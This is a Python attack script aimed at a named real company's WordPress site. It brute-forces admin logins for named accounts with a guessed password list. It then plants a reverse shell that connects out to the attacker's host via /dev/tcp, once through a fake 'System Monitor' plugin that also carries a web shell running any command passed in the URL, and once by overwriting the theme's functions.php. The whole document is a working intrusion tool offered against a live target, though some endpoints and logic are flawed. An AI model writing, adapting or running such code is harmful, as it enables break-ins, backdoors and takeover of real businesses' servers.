#!/usr/bin/env python3
"""
Tysons Limited - WordPress Admin Reverse Shell
"""

import requests
import re
import time
import json
import base64
from urllib.parse import urljoin

class AdminReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.authenticated = False
        
    def brute_force_admin(self, username, password_list):
        """Brute force admin login"""
        
        login_url = f"{self.target}/wp-login.php"
        
        for password in password_list:
            print(f"[*] Trying: {username}:{password}")
            
            data = {
                'log': username,
                'pwd': password,
                'wp-submit': 'Log In',
                'redirect_to': f"{self.target}/wp-admin/",
                'testcookie': '1'
            }
            
            response = self.session.post(login_url, data=data)
            
            if 'wp-admin' in response.url or 'dashboard' in response.text.lower():
                print(f"[!] SUCCESS! {username}:{password}")
                self.authenticated = True
                return True
            
            # Check for error messages
            if 'incorrect' in response.text.lower():
                print(f"[-] Failed")
            else:
                print(f"[?] Unknown response")
            
            time.sleep(1)
        
        return False
    
    def inject_shell_via_plugin(self):
        """Inject shell via plugin installation"""
        
        if not self.authenticated:
            print("[-] Not authenticated")
            return False
        
        # Create plugin with reverse shell
        plugin_code = f'''<?php
        /*
        Plugin Name: System Monitor
        Plugin URI: https://tysons.co.ke
        Description: System monitoring tool
        Version: 1.0
        Author: Admin
        */
        
        // Reverse shell
        function get_reverse_shell() {{
            $ip = "{self.ip}";
            $port = {self.port};
            
            $sock = fsockopen($ip, $port);
            if ($sock) {{
                $descriptorspec = array(
                    0 => array("pipe", "r"),
                    1 => array("pipe", "w"),
                    2 => array("pipe", "w")
                );
                $process = proc_open("/bin/sh", $descriptorspec, $pipes, NULL, NULL);
                if (is_resource($process)) {{
                    fwrite($pipes[0], "bash -i >& /dev/tcp/$ip/$port 0>&1\\n");
                    fclose($pipes[0]);
                    fclose($pipes[1]);
                    fclose($pipes[2]);
                    proc_close($process);
                }}
            }}
        }}
        
        // Trigger on plugin activation
        register_activation_hook(__FILE__, 'get_reverse_shell');
        
        // Also trigger on any page load
        add_action('init', 'get_reverse_shell');
        
        // Web shell
        if (isset($_GET['cmd'])) {{
            echo "<pre>";
            system($_GET['cmd']);
            echo "</pre>";
        }}
        ?>
        '''
        
        # Upload plugin
        plugin_zip = self.create_plugin_zip(plugin_code)
        
        data = {
            'action': 'upload-plugin',
            '_wpnonce': self.get_nonce('plugin'),
            'pluginzip': plugin_zip
        }
        
        response = self.session.post(
            f"{self.target}/wp-admin/admin-ajax.php?action=upload",
            data=data
        )
        
        if response.status_code == 200:
            print("[+] Plugin uploaded successfully")
            print("[+] Reverse shell triggered!")
            return True
        
        return False
    
    def create_plugin_zip(self, code):
        """Create a plugin zip file"""
        
        import zipfile
        import io
        
        zip_buffer = io.BytesIO()
        
        with zipfile.ZipFile(zip_buffer, 'w') as zip_file:
            zip_file.writestr('shell-plugin.php', code)
            zip_file.writestr('readme.txt', 'WordPress Plugin')
        
        return zip_buffer.getvalue()
    
    def inject_shell_via_theme(self):
        """Inject shell via theme editing"""
        
        if not self.authenticated:
            return False
        
        # Edit theme functions.php
        shell_code = f'''<?php
        // Reverse shell function
        function reverse_shell() {{
            system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
        }}
        
        // Trigger on any action
        add_action('init', 'reverse_shell');
        add_action('wp_head', 'reverse_shell');
        add_action('wp_footer', 'reverse_shell');
        ?>
        '''
        
        data = {
            'action': 'update',
            'file': 'functions.php',
            'content': shell_code,
            'theme': 'listivo'
        }
        
        response = self.session.post(
            f"{self.target}/wp-admin/theme-editor.php",
            data=data
        )
        
        if response.status_code == 200:
            print("[+] Theme file updated")
            print("[+] Reverse shell injected!")
            return True
        
        return False
    
    def get_nonce(self, action):
        """Get WordPress nonce"""
        try:
            response = self.session.get(f"{self.target}/wp-admin/")
            if '_wpnonce' in response.text:
                match = re.search(f'name="_wpnonce" value="([^"]+)"', response.text)
                if match:
                    return match.group(1)
        except:
            pass
        return None

# Execute
if __name__ == "__main__":
    attacker_ip = "0.0.0.0"
    attacker_port = 4444
    
    shell = AdminReverseShell("https://www.tysons.co.ke/properties", attacker_ip, attacker_port)
    
    # Brute force admin
    users = ['esanya', 'tysonslimited']
    passwords = [
        'password', 'admin', 'esanya', 'tysons', '123456',
        'esanya2024', 'tysons2024', 'Tysons@2024',
        'wordpress', 'wpadmin', 'admin123'
    ]
    
    for user in users:
        if shell.brute_force_admin(user, passwords):
            print("\n[+] Admin access gained!")
            shell.inject_shell_via_theme()
            shell.inject_shell_via_plugin()
            break
